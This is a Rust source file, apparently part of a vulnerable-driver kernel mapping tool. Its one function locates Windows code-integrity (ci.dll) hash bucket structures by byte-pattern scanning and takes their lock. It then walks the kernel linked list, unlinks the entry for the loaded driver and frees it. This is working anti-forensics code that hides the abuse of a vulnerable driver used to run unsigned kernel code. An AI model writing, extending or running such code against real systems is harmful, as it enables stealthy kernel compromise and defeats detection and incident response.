use std::mem::offset_of;
use std::path::Path;
use peload_rs::backend::LoaderBackend;
use windows_sys::Win32::Foundation::UNICODE_STRING;
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::mapper::cache::PatternSearch;
use crate::mapper::err::MapErr;
use crate::mapper::execute::RsrcAcquired;
use crate::mapper::module::get_module_from_modules;
use crate::mapper::VulnDriverMap;


#[derive(Clone, Copy)]
#[repr(C)]
pub struct HashBucketEntry {
    next: u64,
    driver_name: UNICODE_STRING,
    cert_hash: [u32;5],
}
impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn clear_kernel_buckets(&mut self) -> Result<(), MapErr<T::E>> {
        #[cfg(feature = "logs")]
        log::info!("Clearing kernel buckets...");
        let ci = get_module_from_modules("ci.dll", &self.loaded).map_err(MapErr::ModuleNotFound)?;
        let pattern = [PatternSearch {
            pattern: vec![Some(0x48), Some(0x8B), Some(0x1D), None, None, None, None, Some(0xEB), None, Some(0xF7), Some(0x43), Some(0x40), Some(0x00), Some(0x20), Some(0x00), Some(0x00)],
            offset: 0,
        }];
        let windows_dir = std::env::var("WINDIR").unwrap_or_else(|_| r"C:\Windows".to_string());
        let path = ci.fullpath.replace(r"\SystemRoot", &windows_dir);
        let bucket_list_ref = self.search_pattern(&pattern, "ci.dll", &path, "PAGE")?.ok_or(MapErr::BucketListRefNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("Bucket list hd = {:#x}", bucket_list_ref);
        let pattern = [PatternSearch {
            pattern: vec![Some(0x48), Some(0x8d), Some(0x0d)],
            offset: 0,
        }];
        let list_lock_ref = self.find_pattern_absolute(VirtAddr::new(bucket_list_ref - 50), 50, &pattern)?.ok_or(MapErr::BucketListLockRefNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("list lock ref = {:#x}", list_lock_ref);
        let bucket_lists = self.read_and_resolve_rel_addr(VirtAddr::new(bucket_list_ref), 160, Some(10))?.ok_or(MapErr::BucketListRefNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("bucket_lists = {:#x}", bucket_lists);
        let cache_lock = self.read_and_resolve_rel_addr(VirtAddr::new(list_lock_ref), 160, Some(10))?.ok_or(MapErr::BucketListLockRelNotFound)?;
        #[cfg(feature = "logs")]
        log::debug!("cache_lock = {:#x}", cache_lock);

        #[cfg(feature = "logs")]
        log::info!("Acquire lock..");
        let lock = RsrcAcquired::new(self, cache_lock as _)?;
        let mut entry = lock.mapper.read_memory_t::<u64>(bucket_lists)?;
        let mut prev = bucket_lists;
        let drv_name = Path::new(&lock.mapper.driver_path).file_name().unwrap().to_string_lossy().to_string();
        let search_path = lock.mapper.driver_path.clone();
        let expected_len = (search_path.len() - 2) * 2;
        while entry != 0 {
            let len = lock.mapper.read_memory_t::<u16>(entry + offset_of!(HashBucketEntry, driver_name.Length) as u64)?;
            if len == expected_len as u16 {
                let name_ptr = lock.mapper.read_memory_t::<u64>(entry + offset_of!(HashBucketEntry, driver_name.Buffer) as u64)?;
                let mut name_buf = vec![0u16; expected_len / 2 + 2];
                unsafe {
                    lock.mapper.read_memory(name_ptr, core::slice::from_raw_parts_mut(name_buf.as_mut_ptr() as *mut u8, name_buf.len() * 2))?;
                }
                let cname: String = String::from_utf16_lossy(name_buf.iter().take_while(|&&c| c != 0).copied().collect::<Vec<u16>>().as_slice());
                if cname.contains(&drv_name) {
                    #[cfg(feature = "logs")]
                    log::debug!("found driver kernel bucket at {:#x}", entry);
                    let next = lock.mapper.read_memory_t::<u64>(entry)?;
                    lock.mapper.write_memory_t(prev, next)?;
                    lock.mapper.free_pool(entry)?;
                    #[cfg(feature = "logs")]
                    log::info!("Kernel bucket cleanup completed successfully");
                    return Ok(())
                }
            }
            prev = entry;
            entry = lock.mapper.read_memory_t(entry)?;
        }
        Err(MapErr::KBucketListNotFound)
    }
}